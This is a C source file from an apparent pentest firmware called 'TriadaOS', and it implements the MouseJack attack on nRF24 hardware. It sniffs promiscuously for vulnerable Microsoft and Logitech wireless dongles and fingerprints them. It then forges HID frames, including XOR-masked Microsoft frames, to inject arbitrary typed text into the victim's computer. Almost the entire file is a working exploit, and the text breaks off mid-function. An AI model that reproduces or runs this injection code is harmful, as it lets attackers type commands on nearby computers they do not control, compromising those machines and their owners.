/* triada_nrf24_mj.c - MouseJack sniffer / HID injection for TriadaOS.
 *
 * Pure C11, transport-driven like triada_nrf24_core.c: every device access
 * goes through the callbacks in triada_nrf24.h, so this file compiles both
 * inside ESP-IDF and on the host (tests/triada_nrf24).
 *
 * Implements the publicly documented MouseJack technique (Bastille Research
 * 2016, uC_mousejack / EvilMouse lineage) against vulnerable Microsoft and
 * Logitech wireless dongles:
 *   - promiscuous ESB reception: CRC/auto-ack off, 2 Mbps, 2-byte "noise"
 *     address match, 32-byte captures, channel sweep 2..84
 *   - ESB frame recovery from misaligned captures (two preamble alignments)
 *     with CRC16-CCITT validation, MS/Logitech payload fingerprinting
 *   - HID keystroke injection: Microsoft 19-byte frames (XOR-masked variant
 *     supported), Logitech 10-byte frames, 5 transmissions per frame
 *
 * Protocol facts (frame layouts, register sequences) follow the published
 * research; the code itself is an original implementation.
 */

#include "triada_nrf24.h"

#include <string.h>

/* ==================================================================== */
/* Register map and commands (mirrors triada_nrf24_core.c)              */
/* ==================================================================== */

#define NR_REG_CONFIG      0x00u
#define NR_REG_EN_AA       0x01u
#define NR_REG_EN_RXADDR   0x02u
#define NR_REG_SETUP_AW    0x03u
#define NR_REG_SETUP_RETR  0x04u
#define NR_REG_RF_CH       0x05u
#define NR_REG_RF_SETUP    0x06u
#define NR_REG_STATUS      0x07u
#define NR_REG_RX_ADDR_P0  0x0Au
#define NR_REG_RX_ADDR_P1  0x0Bu
#define NR_REG_RX_ADDR_P2  0x0Cu
#define NR_REG_RX_ADDR_P3  0x0Du
#define NR_REG_RX_ADDR_P4  0x0Eu
#define NR_REG_RX_ADDR_P5  0x0Fu
#define NR_REG_TX_ADDR     0x10u
#define NR_REG_RX_PW_P0    0x11u
#define NR_REG_RX_PW_P1    0x12u
#define NR_REG_RX_PW_P2    0x13u
#define NR_REG_RX_PW_P3    0x14u
#define NR_REG_RX_PW_P4    0x15u
#define NR_REG_RX_PW_P5    0x16u
#define NR_REG_FIFO_STATUS 0x17u
#define NR_REG_DYNPD       0x1Cu
#define NR_REG_FEATURE     0x1Du

#define NR_CMD_W_REGISTER         0x20u
#define NR_CMD_R_REGISTER         0x00u
#define NR_CMD_W_TX_PAYLOAD_NOACK 0xB0u
#define NR_CMD_FLUSH_TX           0xE1u
#define NR_CMD_FLUSH_RX           0xE2u
#define NR_CMD_R_RX_PAYLOAD       0x61u

/* STATUS bits */
#define NR_ST_RX_DR  0x40u
#define NR_ST_TX_DS  0x20u
#define NR_ST_MAX_RT 0x10u
#define NR_ST_CLEAR  (NR_ST_RX_DR | NR_ST_TX_DS | NR_ST_MAX_RT) /* 0x70 */

/* CONFIG bits */
#define NR_CFG_PRIM_RX 0x01u
#define NR_CFG_PWR_UP  0x02u

/* FIFO_STATUS bits */
#define NR_FIFO_RX_EMPTY 0x01u

/* ==================================================================== */
/* MouseJack tuning                                                     */
/* ==================================================================== */

#define NR_MJ_CH_COUNT       83u   /* channels 2..84 */
#define NR_MJ_DWELL_US       500u  /* RX dwell per channel slice */
#define NR_MJ_SLICE_COST_US  540u  /* estimated slice cost when micros() is NULL:
                                * RF_CH write + FIFO poll transfers + dwell */
#define NR_MJ_SLICE_CAP      5000u /* slice guard per poll call */
#define NR_MJ_FIFO_GUARD     8u    /* max RX entries drained per slice */
#define NR_MJ_TX_REPEATS     5u    /* transmissions per frame */
#define NR_MJ_TX_FRAME_US    150u  /* CE-high airtime per frame (2 Mbps, <= 19 B) */
#define NR_MJ_FRAME_GAP_US   5000u /* gap between keystroke frames / keys */
#define NR_MJ_SYNC_GAP_US    2000u /* gap between Microsoft sync frames */
#define NR_MJ_MS_SYNC_FRAMES 6u    /* neutral frames to sync a MS target */

#define NR_MJ_MS_FRAME_LEN   19u
#define NR_MJ_LG_FRAME_LEN   10u

/* 2-byte noise addresses matched by pipes P0/P1 (promiscuous trick: the
 * capture starts at the address match, so the 32-byte FIFO payload holds
 * [5-byte address][PCF+payload+CRC] of the transmitted 5-byte-address frame;
 * P2..P5 take their LSB from these single-byte registers and share the P1
 * upper byte 0xAA). */
static const uint8_t NR_MJ_ADDR_P0[2] = {0x55u, 0x55u};
static const uint8_t NR_MJ_ADDR_P1[2] = {0xAAu, 0xAAu};

/* Logitech wake / sleep-timer-reset frame. */
static const uint8_t NR_MJ_LG_WAKE[NR_MJ_LG_FRAME_LEN] = {0x00u, 0x4Fu, 0x00u, 0x04u, 0xB0u,
                                                          0x10u, 0x00u, 0x00u, 0x00u, 0xEDu};

/* RF_SETUP values: 2 Mbps | PA max (| LNA for RX). */
#define NR_MJ_RF_RX 0x0Fu
#define NR_MJ_RF_TX 0x0Eu

/* ==================================================================== */
/* Transport helpers (same style as triada_nrf24_core.c)                */
/* ==================================================================== */

static bool nr_xfer(const triada_nrf24_t* dev, const uint8_t* tx, uint8_t* rx, size_t len) {
    if (dev == NULL || dev->spi_txrx == NULL) {
        return false;
    }
    return dev->spi_txrx(dev->ctx, tx, rx, len);
}

static bool nr_wr_reg(const triada_nrf24_t* dev, uint8_t reg, uint8_t value) {
    const uint8_t tx[2] = {(uint8_t)(NR_CMD_W_REGISTER | (reg & 0x1Fu)), value};
    uint8_t rx[2];
    return nr_xfer(dev, tx, rx, 2u);
}

static uint8_t nr_rd_reg(const triada_nrf24_t* dev, uint8_t reg) {
    const uint8_t tx[2] = {(uint8_t)(NR_CMD_R_REGISTER | (reg & 0x1Fu)), 0xFFu};
    uint8_t rx[2] = {0u, 0u};
    if (!nr_xfer(dev, tx, rx, 2u)) {
        return 0u;
    }
    return rx[1];
}

static bool nr_cmd(const triada_nrf24_t* dev, uint8_t command) {
    const uint8_t tx[1] = {command};
    uint8_t rx[1];
    return nr_xfer(dev, tx, rx, 1u);
}

static bool nr_wr_buf(const triada_nrf24_t* dev, uint8_t reg, const uint8_t* data, size_t len) {
    uint8_t tx[6];
    uint8_t rx[6];
    if (len > 5u) {
        len = 5u;
    }
    tx[0] = (uint8_t)(NR_CMD_W_REGISTER | (reg & 0x1Fu));
    memcpy(&tx[1], data, len);
    return nr_xfer(dev, tx, rx, len + 1u);
}

static bool nr_wr_payload(const triada_nrf24_t* dev, uint8_t command, const uint8_t* data,
                          size_t len) {
    uint8_t tx[33];
    uint8_t rx[33];
    if (len > 32u) {
        len = 32u;
    }
    tx[0] = command;
    memcpy(&tx[1], data, len);
    return nr_xfer(dev, tx, rx, len + 1u);
}

static void nr_ce(triada_nrf24_t* dev, bool level) {
    if (dev->ce_set != NULL) {
        dev->ce_set(dev->ctx, level);
    }
    dev->ce_level = level;
}

static void nr_wait_us(const triada_nrf24_t* dev, uint32_t us) {
    if (dev->delay_us != NULL) {
        dev->delay_us(dev->ctx, us);
    }
}

/* Same power-down sequence as the jammer/BLE-spam stop (CONFIG first: a
 * CONT_WAVE/PRIM_RX chip only truly stops on PWR_UP=0). */
static void nr_mj_radio_stop(triada_nrf24_t* dev) {
    (void)nr_wr_reg(dev, NR_REG_CONFIG, 0x00u);
    (void)nr_wr_reg(dev, NR_REG_RF_SETUP, 0x0Eu); /* 2 Mbps, PA max, CW off */
    nr_ce(dev, false);
    (void)nr_cmd(dev, NR_CMD_FLUSH_TX);
}

/* ==================================================================== */
/* Pure helpers: CRC16-CCITT, ESB frame recovery                        */
/* ==================================================================== */

uint16_t triada_nrf_crc16_update(uint16_t crc, uint8_t value, uint8_t bits) {
    crc = (uint16_t)(crc ^ ((uint16_t)((uint16_t)value << 8)));
    while (bits-- > 0u) {
        if ((crc & 0x8000u) != 0u) {
            crc = (uint16_t)((crc << 1) ^ 0x1021u);
        } else {
            crc = (uint16_t)(crc << 1);
        }
    }
    return crc;
}

/* Raw capture layout (32 bytes, address match 2 bytes):
 *   [0..4]   5-byte on-air address
 *   [5]      PCF high bits: payload length (upper 6) + PID (lower 2)
 *   [6]      PCF NO_ACK bit (bit 7), payload bits follow misaligned by 1
 *   payload byte x = ((buf[6+x] << 1) & 0xFF) | (buf[7+x] >> 7)
 *   [6+len..8+len] CRC16, misaligned: 7 bits + 8 bits + 1 bit
 * Payload and CRC sit one bit LEFT of the byte grid (after the 9-bit PCF);
 * the whole frame can additionally sit one bit EARLIER in the capture (radio
 * locked one bit late, first address bit consumed), which is why the parse
 * is attempted twice: as-is first, then after a right-shift of the entire
 * buffer (the shift restores the missing first bit as 0, so 0x55-prefixed
 * addresses decode, 0xAA-prefixed ones are lost in that alignment). The CRC
 * covers the raw bit stream as captured: bytes 0..5+len plus the trailing
 * PCF NO_ACK bit. */
bool triada_nrf_esb_parse(const uint8_t* raw, size_t size, triada_nrf_esb_packet_t* pkt) {
    uint8_t buf[37];
    unsigned offset;

    if (raw == NULL || pkt == NULL || size < 10u) {
        return false;
    }
    if (size > sizeof(buf)) {
        size = sizeof(buf);
    }
    memcpy(buf, raw, size);

    for (offset = 0u; offset < 2u; offset++) {
        uint8_t len;
        uint16_t crc_given;
        uint16_t crc_calc;
        size_t x;

        if (offset == 1u) {
            /* shift the whole buffer right by one bit */
            for (x = size; x > 0u; x--) {
                if (x > 1u) {
                    buf[x - 1u] = (uint8_t)(((uint8_t)(buf[x - 2u] << 7)) | (buf[x - 1u] >> 1));
                } else {
                    buf[0] = (uint8_t)(buf[0] >> 1);
                }
            }
        }

        len = (uint8_t)(buf[5] >> 2);
        if (len == 0u || len > (uint8_t)(size - 9u)) {
            continue;
        }

        crc_given = (uint16_t)(((uint16_t)(buf[6u + len] & 0x7Fu) << 9) |
                               ((uint16_t)buf[7u + len] << 1) |
                               ((uint16_t)(buf[8u + len] >> 7)));
        crc_calc = 0xFFFFu;
        for (x = 0u; x < (size_t)len + 6u; x++) {
            crc_calc = triada_nrf_crc16_update(crc_calc, buf[x], 8u);
        }
        crc_calc = triada_nrf_crc16_update(crc_calc, (uint8_t)(buf[6u + len] & 0x80u), 1u);
        if (crc_calc != crc_given) {
            continue;
        }

        pkt->addr_len = 5u;
        memcpy(pkt->address, buf, 5u);
        pkt->length = len;
        for (x = 0u; x < (size_t)len; x++) {
            pkt->payload[x] =
                (uint8_t)((((uint16_t)buf[6u + x] << 1) & 0xFFu) | (buf[7u + x] >> 7));
        }
        pkt->crc_ok = true;
        return true;
    }
    return false;
}

/* ==================================================================== */
/* Fingerprinting (published payload signatures)                        */
/* ==================================================================== */

static uint8_t nr_mj_classify(const triada_nrf_esb_packet_t* pkt) {
    const uint8_t* p = pkt->payload;
    const uint8_t len = pkt->length;

    if (len == NR_MJ_MS_FRAME_LEN) {
        if (p[0] == 0x08u && p[6] == 0x40u) {
            return (uint8_t)TRIADA_NRF_MJ_MS_NANO;
        }
        if (p[0] == 0x0Au) {
            return (uint8_t)TRIADA_NRF_MJ_MS_CRYPT;
        }
    }
    if (p[0] == 0x00u) {
        if (len == NR_MJ_LG_FRAME_LEN && (p[1] == 0xC2u || p[1] == 0x4Fu)) {
            return (uint8_t)TRIADA_NRF_MJ_LOGITECH;
        }
        if (len == 22u && p[1] == 0xD3u) {
            return (uint8_t)TRIADA_NRF_MJ_LOGITECH;
        }
        if (len == 5u && p[1] == 0x40u) {
            return (uint8_t)TRIADA_NRF_MJ_LOGITECH;
        }
    }
    return (uint8_t)TRIADA_NRF_MJ_NONE;
}

const char* triada_nrf_mj_type_name(uint8_t type) {
    switch (type) {
    case TRIADA_NRF_MJ_MS_NANO:
        return "MS";
    case TRIADA_NRF_MJ_MS_CRYPT:
        return "MS*";
    case TRIADA_NRF_MJ_LOGITECH:
        return "LG";
    default:
        return "?";
    }
}

/* ==================================================================== */
/* Target list (dedupe by 5-byte address)                               */
/* ==================================================================== */

static void nr_mj_add_target(triada_nrf_mj_target_t* targets, size_t max, size_t* count,
                             const triada_nrf_esb_packet_t* pkt, uint8_t type) {
    size_t i;
    for (i = 0u; i < *count; i++) {
        if (memcmp(targets[i].address, pkt->address, 5u) == 0) {
            targets[i].hits++;
            targets[i].channel = pkt->channel;
            return;
        }
    }
    if (*count >= max) {
        return;
    }
    memcpy(targets[*count].address, pkt->address, 5u);
    targets[*count].channel = pkt->channel;
    targets[*count].type = type;
    targets[*count].hits = 1u;
    (*count)++;
}

/* ==================================================================== */
/* Promiscuous sniffer                                                  */
/* ==================================================================== */

bool triada_nrf_sniff_start(triada_nrf24_t* dev) {
    uint8_t pw_reg;

    if (dev == NULL || dev->spi_txrx == NULL) {
        return false;
    }
    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u) || !nr_wr_reg(dev, NR_REG_SETUP_RETR, 0x00u) ||
        !nr_wr_reg(dev, NR_REG_DYNPD, 0x00u) || !nr_wr_reg(dev, NR_REG_FEATURE, 0x00u)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_TX) || !nr_cmd(dev, NR_CMD_FLUSH_RX)) {
        return false;
    }
    /* illegal SETUP_AW value -> 2-byte address match */
    if (!nr_wr_reg(dev, NR_REG_SETUP_AW, 0x00u) || !nr_wr_reg(dev, NR_REG_EN_RXADDR, 0x3Fu) ||
        !nr_wr_buf(dev, NR_REG_RX_ADDR_P0, NR_MJ_ADDR_P0, sizeof(NR_MJ_ADDR_P0)) ||
        !nr_wr_buf(dev, NR_REG_RX_ADDR_P1, NR_MJ_ADDR_P1, sizeof(NR_MJ_ADDR_P1)) ||
        !nr_wr_reg(dev, NR_REG_RX_ADDR_P2, 0xA0u) || !nr_wr_reg(dev, NR_REG_RX_ADDR_P3, 0xABu) ||
        !nr_wr_reg(dev, NR_REG_RX_ADDR_P4, 0xACu) || !nr_wr_reg(dev, NR_REG_RX_ADDR_P5, 0xADu)) {
        return false;
    }
    for (pw_reg = NR_REG_RX_PW_P0; pw_reg <= NR_REG_RX_PW_P5; pw_reg++) {
        if (!nr_wr_reg(dev, pw_reg, 32u)) {
            return false;
        }
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, (uint8_t)TRIADA_NRF_MJ_CH_MIN) ||
        !nr_wr_reg(dev, NR_REG_RF_SETUP, NR_MJ_RF_RX) ||
        !nr_wr_reg(dev, NR_REG_CONFIG, (uint8_t)(NR_CFG_PWR_UP | NR_CFG_PRIM_RX))) {
        return false;
    }
    nr_ce(dev, true);

    dev->jamming = false;
    dev->spamming = false;
    dev->sniffing = true;
    dev->sniff_ch_idx = 0u;
    dev->current_channel = (uint8_t)TRIADA_NRF_MJ_CH_MIN;
    return true;
}

void triada_nrf_sniff_stop(triada_nrf24_t* dev) {
    if (dev == NULL) {
        return;
    }
    if (dev->spi_txrx != NULL) {
        nr_mj_radio_stop(dev);
        (void)nr_cmd(dev, NR_CMD_FLUSH_RX);
    }
    dev->sniffing = false;
}

/* One channel slice: retune, dwell, drain the RX FIFO and try to decode one
 * frame. Returns true with pkt filled (channel included) on a CRC-valid
 * capture. */
static bool nr_mj_sniff_slice(triada_nrf24_t* dev, triada_nrf_esb_packet_t* pkt) {
    const uint8_t ch = (uint8_t)(TRIADA_NRF_MJ_CH_MIN + (dev->sniff_ch_idx % NR_MJ_CH_COUNT));
    uint8_t raw[32];
    uint8_t tx[33];
    uint8_t rx[33];
    unsigned guard = 0u;

    nr_ce(dev, false);
    (void)nr_wr_reg(dev, NR_REG_RF_CH, ch);
    nr_ce(dev, true);
    nr_wait_us(dev, NR_MJ_DWELL_US);
    dev->current_channel = ch;

    while (guard < NR_MJ_FIFO_GUARD) {
        if ((nr_rd_reg(dev, NR_REG_FIFO_STATUS) & NR_FIFO_RX_EMPTY) != 0u) {
            return false;
        }
        tx[0] = NR_CMD_R_RX_PAYLOAD;
        memset(&tx[1], 0xFF, 32u);
        if (!nr_xfer(dev, tx, rx, 33u)) {
            return false;
        }
        guard++;
        memcpy(raw, &rx[1], 32u);
        if (triada_nrf_esb_parse(raw, sizeof(raw), pkt)) {
            pkt->channel = ch;
            (void)nr_cmd(dev, NR_CMD_FLUSH_RX);
            return true;
        }
    }
    /* undecodable entries are piling up: drop them */
    (void)nr_cmd(dev, NR_CMD_FLUSH_RX);
    return false;
}

bool triada_nrf_sniff_poll(triada_nrf24_t* dev, triada_nrf_esb_packet_t* pkt, uint32_t budget_us) {
    bool use_micros;
    uint32_t start = 0u;
    uint32_t spent = 0u;
    uint32_t i;

    if (dev == NULL || dev->spi_txrx == NULL || pkt == NULL || !dev->sniffing) {
        return false;
    }
    use_micros = (dev->micros != NULL);
    if (use_micros) {
        start = dev->micros(dev->ctx);
    }

    for (i = 0u; i < NR_MJ_SLICE_CAP; i++) {
        if (nr_mj_sniff_slice(dev, pkt)) {
            dev->sniff_ch_idx = (uint8_t)((dev->sniff_ch_idx + 1u) % NR_MJ_CH_COUNT);
            return true;
        }
        dev->sniff_ch_idx = (uint8_t)((dev->sniff_ch_idx + 1u) % NR_MJ_CH_COUNT);
        if (use_micros) {
            if ((dev->micros(dev->ctx) - start) >= budget_us) {
                break;
            }
        } else {
            spent += NR_MJ_SLICE_COST_US;
            if (spent >= budget_us) {
                break;
            }
        }
    }
    return false;
}

bool triada_nrf_mj_scan_poll(triada_nrf24_t* dev, triada_nrf_mj_target_t* targets, size_t max,
                             size_t* count, uint32_t budget_us) {
    bool use_micros;
    triada_nrf_esb_packet_t pkt;
    uint32_t start = 0u;
    uint32_t spent = 0u;
    uint32_t i;

    if (dev == NULL || dev->spi_txrx == NULL || targets == NULL || max == 0u || count == NULL ||
        !dev->sniffing) {
        return false;
    }
    use_micros = (dev->micros != NULL);
    if (use_micros) {
        start = dev->micros(dev->ctx);
    }

    for (i = 0u; i < NR_MJ_SLICE_CAP; i++) {
        if (nr_mj_sniff_slice(dev, &pkt)) {
            const uint8_t type = nr_mj_classify(&pkt);
            if (type != (uint8_t)TRIADA_NRF_MJ_NONE) {
                nr_mj_add_target(targets, max, count, &pkt, type);
            }
            dev->sniff_ch_idx = (uint8_t)((dev->sniff_ch_idx + 1u) % NR_MJ_CH_COUNT);
        } else {
            dev->sniff_ch_idx = (uint8_t)((dev->sniff_ch_idx + 1u) % NR_MJ_CH_COUNT);
            if (use_micros) {
                if ((dev->micros(dev->ctx) - start) >= budget_us) {
                    break;
                }
            } else {
                spent += NR_MJ_SLICE_COST_US;
                if (spent >= budget_us) {
                    break;
                }
            }
        }
    }
    return true;
}

/* ==================================================================== */
/* HID keystroke injection                                              */
/* ==================================================================== */

/* TX bring-up for one injection session: 5-byte address, auto-ack off,
 * 2 Mbps, PA max, fixed payload width (19 MS / 10 LG), CE low. */
static bool nr_mj_tx_setup(triada_nrf24_t* dev, const triada_nrf_mj_target_t* target) {
    const uint8_t frame_len = (target->type == TRIADA_NRF_MJ_LOGITECH) ? NR_MJ_LG_FRAME_LEN
                                                                       : NR_MJ_MS_FRAME_LEN;

    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u) || !nr_wr_reg(dev, NR_REG_SETUP_RETR, 0x00u) ||
        !nr_wr_reg(dev, NR_REG_SETUP_AW, 0x03u) || /* 5-byte address */
        !nr_wr_reg(dev, NR_REG_DYNPD, 0x00u) || !nr_wr_reg(dev, NR_REG_FEATURE, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, target->channel) ||
        !nr_wr_reg(dev, NR_REG_RF_SETUP, NR_MJ_RF_TX) ||
        !nr_wr_buf(dev, NR_REG_TX_ADDR, target->address, 5u) ||
        !nr_wr_buf(dev, NR_REG_RX_ADDR_P0, target->address, 5u) || /* ACK pipe (AA off) */
        !nr_wr_reg(dev, NR_REG_RX_PW_P0, frame_len) ||
        !nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_TX) || !nr_cmd(dev, NR_CMD_FLUSH_RX) ||
        !nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP)) {
        return false;
    }
    nr_wait_us(dev, 5000u); /* power-up */
    return true;
}

/* Transmit one frame NR_MJ_TX_REPEATS times (NOACK payloads, CE pulses). */
static bool nr_mj_tx_frame(triada_nrf24_t* dev, const uint8_t* frame, uint8_t len) {
    uint8_t r;
    if (len > 32u) {
        len = 32u;
    }
    for (r = 0u; r < NR_MJ_TX_REPEATS; r++) {
        (void)nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR);
        if (!nr_wr_payload(dev, NR_CMD_W_TX_PAYLOAD_NOACK, frame, len)) {
            return false;
        }
        nr_ce(dev, true);
        nr_wait_us(dev, NR_MJ_TX_FRAME_US);
        nr_ce(dev, false);
    }
    return true;
}

/* Microsoft 19-byte frame: [0]=0x08, [4..5]=sequence LE, [6]=0x43,
 * keystroke frames carry [7]=modifier and [9]=HID usage; [18] is the
 * inverted XOR checksum. MS_CRYPT targets mask bytes 4..18 with the address
 * bytes (frame[i] ^= addr[(i-4) % 5]). Non-keystroke (neutral/release)
 * frames leave the modifier/usage bytes zero. */
static bool nr_mj_ms_frame_tx(triada_nrf24_t* dev, const triada_nrf_mj_target_t* target,
                              uint8_t modifier, uint8_t usage, bool keystroke) {
    const uint16_t seq = dev->mj_ms_seq;
    uint8_t frame[NR_MJ_MS_FRAME_LEN] = {0u};
    uint8_t checksum = 0u;
    uint8_t i;

    frame[0] = 0x08u;
    frame[4] = (uint8_t)(seq & 0xFFu);
    frame[5] = (uint8_t)((seq >> 8) & 0xFFu);
    frame[6] = 0x43u;
    if (keystroke) {
        frame[7] = modifier;
        frame[9] = usage;
    }
    for (i = 0u; i < NR_MJ_MS_FRAME_LEN - 1u; i++) {
        checksum = (uint8_t)(checksum ^ frame[i]);
    }
    frame[NR_MJ_MS_FRAME_LEN - 1u] = (uint8_t)~checksum;
    if (target->type == TRIADA_NRF_MJ_MS_CRYPT) {
        for (i = 4u; i < NR_MJ_MS_FRAME_LEN; i++) {
            frame[i] = (uint8_t)(frame[i] ^ target->address[(uint8_t)(i - 4u) % 5u]);
        }
    }
    dev->mj_ms_seq = (uint16_t)(seq + 1u);
    return nr_mj_tx_frame(dev, frame, NR_MJ_MS_FRAME_LEN);
}

/* Logitech 10-byte keystroke frame: [1]=0xC1, [2]=modifier, [3..8]=HID
 * keycodes, [9]=two's-complement checksum over bytes 0..8. */
static bool nr_mj_lg_frame_tx(triada_nrf24_t* dev, uint8_t modifier, const uint8_t keys[6]) {
    uint8_t frame[NR_MJ_LG_FRAME_LEN] = {0u};
    uint8_t sum = 0u;
    uint8_t i;

    frame[1] = 0xC1u;
    frame[2] = modifier;
    memcpy(&frame[3], keys, 6u);
    for (i = 0u; i < NR_MJ_LG_FRAME_LEN - 1u; i++) {
        sum = (uint8_t)(sum + frame[i]);
    }
    frame[NR_MJ_LG_FRAME_LEN - 1u] = (uint8_t)(0x100u - sum);
    return nr_mj_tx_frame(dev, frame, NR_MJ_LG_FRAME_LEN);
}

/* One-time target sync: Microsoft dongles need a run of neutral frames to
 * lock onto the sequence counter, Logitech dongles need a wake frame to
 * reset their sleep timer. Skipped for the target synced last. */
static bool nr_mj_sync_if_needed(triada_nrf24_t* dev, const triada_nrf_mj_target_t* target) {
    uint8_t i;
    bool ok = true;

    if (dev->mj_sync_valid && memcmp(dev->mj_sync_addr, target->address, 5u) == 0) {
        return true;
    }
    if (target->type == TRIADA_NRF_MJ_LOGITECH) {
        ok = nr_mj_tx_frame(dev, NR_MJ_LG_WAKE, NR_MJ_LG_FRAME_LEN);
        nr_wait_us(dev, NR_MJ_FRAME_GAP_US);
    } else {
        for (i = 0u; i < NR_MJ_MS_SYNC_FRAMES; i++) {
            if (!nr_mj_ms_frame_tx(dev, target, 0u, 0u, false)) {
                ok = false;
                break;
            }
            nr_wait_us(dev, NR_MJ_SYNC_GAP_US);
        }
    }
    if (ok) {
        memcpy(dev->mj_sync_addr, target->address, 5u);
        dev->mj_sync_valid = true;
    }
    return ok;
}

bool triada_nrf_mj_send_key(triada_nrf24_t* dev, const triada_nrf_mj_target_t* target,
                            uint8_t modifier, uint8_t hid_usage) {
    bool down_ok;
    bool up_ok;

    if (dev == NULL || dev->spi_txrx == NULL || target == NULL) {
        return false;
    }
    if (target->type != TRIADA_NRF_MJ_MS_NANO && target->type != TRIADA_NRF_MJ_MS_CRYPT &&
        target->type != TRIADA_NRF_MJ_LOGITECH) {
        return false;
    }
    if (!nr_mj_tx_setup(dev, target)) {
        return false;
    }
    if (!nr_mj_sync_if_needed(dev, target)) {
        return false;
    }

    if (target->type == TRIADA_NRF_MJ_LOGITECH) {
        const uint8_t keys[6] = {hid_usage, 0u, 0u, 0u, 0u, 0u};
        const uint8_t up[6] = {0u, 0u, 0u, 0u, 0u, 0u};
        down_ok = nr_mj_lg_frame_tx(dev, modifier, keys);
        nr_wait_us(dev, NR_MJ_FRAME_GAP_US);
        up_ok = nr_mj_lg_frame_tx(dev, 0u, up);
        nr_wait_us(dev, NR_MJ_FRAME_GAP_US);
    } else {
        down_ok = nr_mj_ms_frame_tx(dev, target, modifier, hid_usage, true);
        nr_wait_us(dev, NR_MJ_FRAME_GAP_US);
        up_ok = nr_mj_ms_frame_tx(dev, target, 0u, 0u, false);
        nr_wait_us(dev, NR_MJ_FRAME_GAP_US);
    }
    return down_ok && up_ok;
}

bool triada_nrf_mj_inject_text(triada_nrf24_t* dev, const triada_nrf_mj_target_t* target,
                               const char* text) {
    size_t i;

    if (dev == NULL || target == NULL || text == NULL) {
        return false;
    }
    /* nothing mappable in the text: skip the radio session entirely */
    for (i = 0u; text[i] != '\0'; i++) {
        uint8_t mod = 0u;
        uint8_t usage = 0u;
        if (triada_nrf_hid_ascii((uint8_t)text[i], &mod, &usage) || text[i] == '\n' ||
            text[i] == '\t') {
            break;
        }
    }
    if (text[i] == '\0') {
        return true;
    }

    for (i = 0u; text[i] != '\0'; i++) {
        uint8_t mod = 0u;
        uint8_t usage = 0u;
        if (triada_nrf_hid_ascii((uint8_t)text[i], &mod, &usage)) {
            if (!triada_nrf_mj_send_key(dev, target, mod, usage)) {
                return false;
            }
        } else if (text[i] == '\n') {
            if (!triada_nrf_mj_send_key(dev, target, 0u, 0x28u)) { /* Enter */
                return false;
            }
        } else if (text[i] == '\t') {
            if (!triada_nrf_mj_send_key(dev, target, 0u, 0x2Bu)) { /* Tab */
                return false;
            }
        } else {
            continue; /* unsupported character */
        }
    }
    return true;
}

/* ==================================================================== */
/* ASCII -> USB HID keyboard usage table (pure, host-testable)          */
/* ==================================================================== */

bool triada_nrf_hid_ascii(uint8_t c, uint8_t* modifier, uint8_t* usage) {
    uint8_t mod = 0u;
    uint8_t key = 0u;

    if (c >= 'a' && c <= 'z') {
        key = (uint8_t)(0x04u + (uint8_t)(c - 'a')); /* a..z = 0x04..0x1D */
    } else if (c >= 'A' && c <= 'Z') {
        key = (uint8_t)(0x04u + (uint8_t)(c - 'A'));
        mod = 0x02u; /* left shift */
    } else if (c >= '1' && c <= '9') {
        key = (uint8_t)(0x1Eu + (uint8_t)(c - '1')); /* 1..9 = 0x1E..0x26 */
    } else {
        switch (c) {
        case ' ':
            key = 0x2Cu; /* space */
            break;
        case '0':
            key = 0x27u;
            break;
        case '!':
            key = 0x1Eu;
            mod = 0x02u;
            break;
        case '"':
            key = 0x1Fu;
            mod = 0x02u;
            break;
        case '#':
            key = 0x20u;
            mod = 0x02u;
            break;
        case '$':
            key = 0x21u;
            mod = 0x02u;
            break;
        case '%':
            key = 0x22u;
            mod = 0x02u;
            break;
        case '&':
            key = 0x24u;
            mod = 0x02u;
            break;
        case '\'':
            key = 0x34u; /* quote, unshifted */
            break;
        case '(':
            key = 0x26u;
            mod = 0x02u;
            break;
        case ')':
            key = 0x27u;
            mod = 0x02u;
            break;
        case '*':
            key = 0x25u;
            mod = 0x02u;
            break;
        case '+':
            key = 0x2Eu; /* equal */
            mod = 0x02u;
            break;
        case ',':
            key = 0x36u;
            break;
        case '-':
            key = 0x2Du;
            break;
        case '.':
            key = 0x37u;
            break;
        case '/':
            key = 0x38u;
            break;
        case ':':
            key = 0x37u;
            mod = 0x02u;
            break;
        case ';':
            key = 0x33u;
            break;
        case '<':
            key = 0x36u;
            mod = 0x02u;
            break;
        case '=':
            key = 0x2Eu;
            break;
        case '>':
            key = 0x37u;
            mod = 0x02u;
            break;
        case '?':
            key = 0x38u;
            mod = 0x02u;
            break;
        case '@':
            key = 0x1Fu; /* shift+2 */
            mod = 0x02u;
            break;
        case '[':
            key = 0x2Fu;
            break;
        case '\\':
            key = 0x31u;
            break;
        case ']':
            key = 0x30u;
            break;
        case '^':
            key = 0x23u; /* shift+6 */
            mod = 0x02u;
            break;
        case '_':
            key = 0x2Du;
            mod = 0x02u;
            break;
        case '`':
            key = 0x35u; /* grave */
            break;
        case '{':
            key = 0x2Fu;
            mod = 0x02u;
            break;
        case '|':
            key = 0x31u;
            mod = 0x02u;
            break;
        case '}':
            key = 0x30u;
            mod = 0x02u;
            break;
        case '~':
            key = 0x35u;
            mod = 0x02u;
            break;
        default:
            key = 0u;
            break;
        }
    }
    if (key == 0u) {
        return false;
    }
    if (modifier != NULL) {
        *modifier = mod;
    }
    if (usage != NULL) {
        *usage = key;
    }
    return true;
}

size_t triada_nrf_hid_ascii_to_reports(const char* text, uint8_t* out_mod, uint8_t* out_usage,
                                       size_t max) {
    size_t n = 0u;
    size_t i;

    if (text == NULL || out_mod == NULL || out_usage == NULL) {
        return 0u;
    }
    for (i = 0u; text[i] != '\0'; i++) {
        uint8_t mod = 0u;
        uint8_t usage = 0u;
        if (n >= max) {
            break;
        }
        if (triada_nrf_hid_ascii((uint8_t)text[i], &mod, &usage)) {
            out_mod[n] = mod;
            out_usage[n] = usage;
            n++;
        } else if (text[i] == '\n') {
            out_mod[n] = 0u;
